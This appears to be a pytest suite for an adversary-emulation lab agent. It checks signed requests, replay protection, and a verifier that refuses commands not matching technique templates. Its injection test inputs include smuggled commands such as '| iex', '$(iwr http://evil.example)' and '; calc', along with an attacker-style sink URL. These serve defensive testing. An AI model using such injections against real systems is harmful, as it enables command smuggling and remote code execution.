"""Agent protocol: request/response signing, freshness, replay, and the template verifier."""

import importlib.util
import json
import re
import secrets
from pathlib import Path

import pytest

from spoor.agent import protocol
from spoor.agent.protocol import ReplayGuard, request_mac, response_mac
from spoor.agent.templates import (
    PLACEHOLDER_CLASSES,
    SINK_URL_PATTERN,
    SINK_URL_RE,
    allowlist_block,
    build_allowlist,
    check_command,
    template_pattern,
)
from spoor.config import ConfigError, load_config
from spoor.generator import CampaignSettings, generate
from spoor.library import get_library
from tests.fake_agent import BadResponse
from tests.test_agent_slice import TARGET_IP, admin, enrolled_agent, lab_app  # noqa: F401 (fixtures below)  # noqa: F401

ROOT = Path(__file__).resolve().parent.parent
SINK = "http://192.168.56.2:8000/sink"


# ---------------------------------------------------------------------- signatures
def test_request_and_response_macs_are_domain_separated():
    key = b"k" * 32
    req = request_mac(key, "100", "a" * 32, "post", "/agent/v1/poll", b"{}")
    assert req == request_mac(key, "100", "a" * 32, "POST", "/agent/v1/poll", b"{}")
    assert req != request_mac(key, "100", "a" * 32, "POST", "/agent/v1/poll?x=1", b"{}")
    assert req != request_mac(key, "100", "a" * 32, "POST", "/agent/v1/poll", b"{} ")
    assert req != request_mac(key, "101", "a" * 32, "POST", "/agent/v1/poll", b"{}")
    assert response_mac(key, "100", "a" * 32, 200, b"{}") != req
    assert response_mac(key, "100", "a" * 32, 200, b"{}") != response_mac(
        key, "100", "b" * 32, 200, b"{}"
    )
    assert protocol.macs_equal(req, req) and not protocol.macs_equal(req, req[:-1] + "0")


def test_replay_guard_freshness_and_process_start_floor():
    guard = ReplayGuard(started_at=1000.0)
    assert guard.fresh("1000", now=1000) is None
    assert "predates" in guard.fresh("999", now=1000)  # signed before this process started
    assert "skew" in guard.fresh("1301", now=1000)  # from the future
    assert "skew" in guard.fresh("1100", now=1401)  # too old
    assert "malformed" in guard.fresh("12.5", now=1000)
    assert "malformed" in guard.fresh("", now=1000)
    nonce = "c" * 32
    assert guard.remember("a" * 32, nonce, now=1000)
    assert not guard.remember("a" * 32, nonce, now=1200)  # replay inside the window
    assert guard.remember("b" * 32, nonce, now=1200)  # per agent


def test_signed_requests_are_checked(admin, lab_app, clock):  # noqa: F811
    _, agent = enrolled_agent(lab_app, admin, clock)
    ok = agent.signed("/agent/v1/poll", {})
    assert ok[0] == 200

    # Wrong key.
    status, _, r = agent.signed("/agent/v1/poll", {}, key=b"x" * 44, verify=False)
    assert status == 401 and "bad signature" in r.text
    assert "x-spoor-sig" not in r.headers  # refusals are not signed

    # Same nonce twice.
    nonce = secrets.token_hex(16)
    assert agent.signed("/agent/v1/poll", {}, nonce=nonce)[0] == 200
    status, _, r = agent.signed("/agent/v1/poll", {}, nonce=nonce, verify=False)
    assert status == 401 and "replayed" in r.text

    # Clock skew either way (Spoor has been up a while, so "too old" isn't "predates").
    lab_app.state.replay_guard.started_at = clock() - 1000
    for ts in (int(clock()) - 301, int(clock()) + 301):
        status, _, r = agent.signed("/agent/v1/poll", {}, ts=ts, verify=False)
        assert status == 401 and "skew" in r.text

    # Signed before Spoor started (e.g. captured before a restart emptied the nonce cache).
    lab_app.state.replay_guard.started_at = clock() + 60
    status, _, r = agent.signed("/agent/v1/poll", {}, verify=False)
    assert status == 401 and "predates" in r.text
    lab_app.state.replay_guard.started_at = clock() - 60

    # The query string is part of what's signed.
    status, _, r = agent.signed(
        "/agent/v1/poll?extra=1", {}, sign_path="/agent/v1/poll", verify=False
    )
    assert status == 401 and "bad signature" in r.text
    assert agent.signed("/agent/v1/poll?extra=1", {})[0] == 200

    # Unknown agent id.
    real = agent.agent_id
    agent.agent_id = "0" * 32
    status, _, r = agent.signed("/agent/v1/poll", {}, verify=False)
    assert status == 401 and "unknown agent" in r.text
    agent.agent_id = real


def test_responses_are_bound_to_the_request_nonce(admin, lab_app, clock):  # noqa: F811
    _, agent = enrolled_agent(lab_app, admin, clock)
    nonce = secrets.token_hex(16)
    _, _, r = agent.signed("/agent/v1/poll", {}, nonce=nonce)
    # Replaying that captured response to an agent that sent a different nonce fails.
    with pytest.raises(BadResponse):
        agent._verify(r, agent.secret, secrets.token_hex(16))
    with pytest.raises(BadResponse):
        agent._verify(r, b"another agent's secret", nonce)
    agent._verify(r, agent.secret, nonce)  # the genuine pairing verifies


def test_replaced_agent_is_told_to_stop(admin, lab_app, clock):  # noqa: F811
    tid, old = enrolled_agent(lab_app, admin, clock)
    enrolled_agent(lab_app, admin, clock)  # reinstalled on another target record
    db = lab_app.state.db
    db.set_agent_status(db.agent_by_uid(old.agent_id).id, "replaced")
    assert old.poll() == "stop"


def test_oversized_and_malformed_bodies(admin, lab_app, clock):  # noqa: F811
    _, agent = enrolled_agent(lab_app, admin, clock)
    status, _, _ = agent.signed("/agent/v1/poll", {"pad": "x" * 70_000}, verify=False)
    assert status == 413
    status, data, _ = agent.signed("/agent/v1/result", {"step_id": "nope"})
    assert status == 404 and data["ack"] is False
    status, data, _ = agent.signed("/agent/v1/result", {"step_id": 999999})
    assert status == 404 and data["error"] == "unknown step"


# ---------------------------------------------------------------------- templates (rule 1)
def all_generated_steps(seeds=range(40)):
    lib = get_library()
    s = CampaignSettings(allow_system_changes=True, noise=1.0, sink_url=SINK)
    for seed in seeds:
        yield from generate(lib, s, [{"id": 1, "mode": "agent"}], seed=seed).steps


def test_every_generated_step_passes_the_verifier():
    allow = build_allowlist(get_library())
    seen = set()
    for step in all_generated_steps():
        reason = check_command(
            allow,
            technique_id=step.technique_id,
            phase="cleanup" if step.is_cleanup else "run",
            shell=step.shell,
            command=step.command,
            sink_url=SINK,
        )
        assert reason is None, (step.technique_id, reason, step.command)
        seen.add(step.technique_id)
    assert len(seen) > len(allow) // 2  # the sample covers most of the library


def sample(predicate=lambda t: True):
    """A real generated step whose template matches ``predicate``."""
    allow = build_allowlist(get_library())
    for step in all_generated_steps():
        template = allow[step.technique_id]["cleanup" if step.is_cleanup else "run"]
        if predicate(template):
            return allow, step
    raise AssertionError("no matching technique")


def verify(allow, step, command=None, **kw):
    args = dict(
        technique_id=step.technique_id,
        phase="cleanup" if step.is_cleanup else "run",
        shell=step.shell,
        command=step.command if command is None else command,
        sink_url=SINK,
    )
    return check_command(allow, **(args | kw))


INJECTIONS = [
    lambda c: c + " ; calc",
    lambda c: c + " & calc.exe",
    lambda c: c + " | iex",
    lambda c: c + " $(iwr http://evil.example)",
    lambda c: c + " `calc`",
    lambda c: c + " -ExtraArg 1",
    lambda c: c + "\ncalc.exe",
    lambda c: "calc.exe & " + c,
    lambda c: c + " ",
    lambda c: c[:-1],
]


@pytest.mark.parametrize("inject", INJECTIONS)
def test_injection_attempts_are_refused(inject):
    allow, step = sample()
    assert verify(allow, step) is None
    assert verify(allow, step, inject(step.command)) == (
        "command does not match the technique's template"
    )


def test_placeholders_only_accept_their_character_class():
    allow, step = sample(lambda t: "@@name@@" in t)
    name = re.search(PLACEHOLDER_CLASSES["name"], step.command)  # noqa: F841
    template = allow[step.technique_id]["cleanup" if step.is_cleanup else "run"]
    pattern = template_pattern(template, SINK)
    for bad in ("a b c d", "ab;cd", "abc$(x)", "ab`cd", "abc", "x" * 33, "abc'd", 'abc"d'):
        filled = template.replace("@@name@@", bad).replace("@@sink@@", SINK)
        filled = filled.replace("@@hex@@", "0123abcd")
        assert pattern.fullmatch(filled) is None, bad
    good = template.replace("@@name@@", "updateSync42").replace("@@sink@@", SINK)
    assert pattern.fullmatch(good.replace("@@hex@@", "0123abcd"))


def test_sink_must_be_the_enrolled_url():
    allow, step = sample(lambda t: "@@sink@@" in t)
    assert verify(allow, step) is None
    evil = step.command.replace(SINK, "http://evil.example/sink")
    assert verify(allow, step, evil) is not None
    assert verify(allow, step, sink_url="http://10.0.0.9:8000/sink") is not None


def test_wrong_technique_phase_or_shell_is_refused():
    allow, step = sample()
    assert "unknown technique" in verify(allow, step, technique_id="not-a-technique")
    assert "unknown technique" in verify(allow, step, technique_id=step.technique_id.upper())
    assert "unknown phase" in verify(allow, step, phase="setup")
    other_shell = next(s for s in ("cmd", "powershell") if s != step.shell)
    assert "shell" in verify(allow, step, shell=other_shell)
    no_cleanup = next(tid for tid, e in allow.items() if not e["cleanup"])
    assert "no cleanup" in check_command(
        allow, technique_id=no_cleanup, phase="cleanup", shell=allow[no_cleanup]["shell"],
        command="whoami", sink_url=SINK,
    )  # fmt: skip


# ---------------------------------------------------------------------- generated files
def test_embedded_allowlist_is_up_to_date():
    agent = (ROOT / "spoor" / "agent" / "ps" / "agent.ps1").read_text(encoding="utf-8")
    assert allowlist_block(get_library()) in agent, "run: python scripts/gen_agent_allowlist.py"
    block = agent.split("$SpoorAllowlistJson = @'\n", 1)[1].split("\n'@", 1)[0]
    assert json.loads(block) == build_allowlist(get_library())


def test_uninstall_script_copy_is_up_to_date():
    packaged = (ROOT / "spoor" / "agent" / "ps" / "Uninstall-SpoorAgent.ps1").read_bytes()
    assert (ROOT / "scripts" / "Uninstall-SpoorAgent.ps1").read_bytes() == packaged, (
        "run: python scripts/gen_agent_allowlist.py"
    )


def test_logon_deny_function_is_identical_in_agent_and_uninstaller():
    def fn(name):
        text = (ROOT / "spoor" / "agent" / "ps" / name).read_text(encoding="utf-8")
        return re.search(r"^function Set-SpoorLogonDeny.*?^}\n", text, re.S | re.M).group(0)

    assert fn("agent.ps1") == fn("Uninstall-SpoorAgent.ps1")


def test_placeholder_classes_match_the_powershell_agent():
    agent = (ROOT / "spoor" / "agent" / "ps" / "agent.ps1").read_text(encoding="utf-8")
    for name, cls in PLACEHOLDER_CLASSES.items():
        assert f"{name:<4} = '{cls}'" in agent or f"{name} = '{cls}'" in agent, name
    sink = re.search(r"^\$SpoorSinkUrlPattern = '(.*)'$", agent, re.M).group(1)
    assert sink == SINK_URL_PATTERN


def load_generator_script():
    spec = importlib.util.spec_from_file_location(
        "gen_agent_allowlist", ROOT / "scripts" / "gen_agent_allowlist.py"
    )
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_shared_test_vectors_are_up_to_date():
    """tests/agent/vectors.json feeds the Pester tests; it must match the Python verdicts."""
    expected = load_generator_script().vectors_json()
    actual = (ROOT / "tests" / "agent" / "vectors.json").read_text(encoding="utf-8")
    assert actual == expected, "run: python scripts/gen_agent_allowlist.py"


def test_vectors_cover_every_injection_kind_and_both_verdicts():
    vectors = json.loads((ROOT / "tests" / "agent" / "vectors.json").read_text(encoding="utf-8"))
    whys = {c["why"] for c in vectors["commands"]}
    assert {"semicolon", "subexpression", "backticks", "extra-arg", "newline"} <= whys
    assert {"other-sink", "unsafe-sink", "wrong-shell", "unknown-technique"} <= whys
    assert any(c["ok"] for c in vectors["commands"])
    assert {c["ok"] for c in vectors["sink_urls"]} == {True, False}


# ---------------------------------------------------------------------- the sink URL
@pytest.mark.parametrize(
    "url,ok",
    [
        ("http://192.168.56.2:8000/sink", True),
        ("http://[fd00::5]:8000/sink", True),
        ('http://192.168.56.2:8000/sink"', False),
        ("http://192.168.56.2:8000/sink;calc", False),
        ("http://192.168.56.2:8000/sink?x=1", False),
        ("http://192.168.56.2:8000/$(calc)", False),
    ],
)
def test_an_unsafe_sink_url_refuses_every_sink_command(url, ok):
    allow, step = sample(lambda t: "@@sink@@" in t)
    command = step.command.replace(SINK, url.rstrip("/"))
    assert (verify(allow, step, command, sink_url=url) is None) is ok


def test_generated_names_always_fit_the_name_class():
    from spoor.generator import _NAME_PREFIX, _NAME_SUFFIX

    name_re = re.compile(PLACEHOLDER_CLASSES["name"])
    for prefix in _NAME_PREFIX:
        for suffix in _NAME_SUFFIX:
            for digits in ("10", "99"):
                assert name_re.fullmatch(prefix + suffix + digits), prefix + suffix


@pytest.mark.parametrize(
    "host,ok",
    [
        ("192.168.56.2", True),
        ("spoor.lab.local", True),
        ("fd00::5", True),
        ("http://192.168.56.2", False),
        ("192.168.56.2:8000", False),
        ("fe80::1%eth0", False),
        ("192.168.56.2/sink", False),
        ('192.168.56.2"', False),
        ("192.168.56.2;calc", False),
        ("spoor lab", False),
    ],
)
def test_advertise_host_must_be_a_plain_host(host, ok):
    env = {"SPOOR_ADMIN_PASSWORD": "long-enough", "SPOOR_ADVERTISE_HOST": host}
    if ok:
        assert load_config(env).advertise_host == host
    else:
        with pytest.raises(ConfigError):
            load_config(env)


def test_ipv6_advertise_host_is_bracketed_in_urls():
    cfg = load_config({"SPOOR_ADMIN_PASSWORD": "long-enough", "SPOOR_ADVERTISE_HOST": "fd00::5"})
    assert cfg.sink_url == "http://[fd00::5]:8000/sink"
    assert SINK_URL_RE.fullmatch(cfg.sink_url)
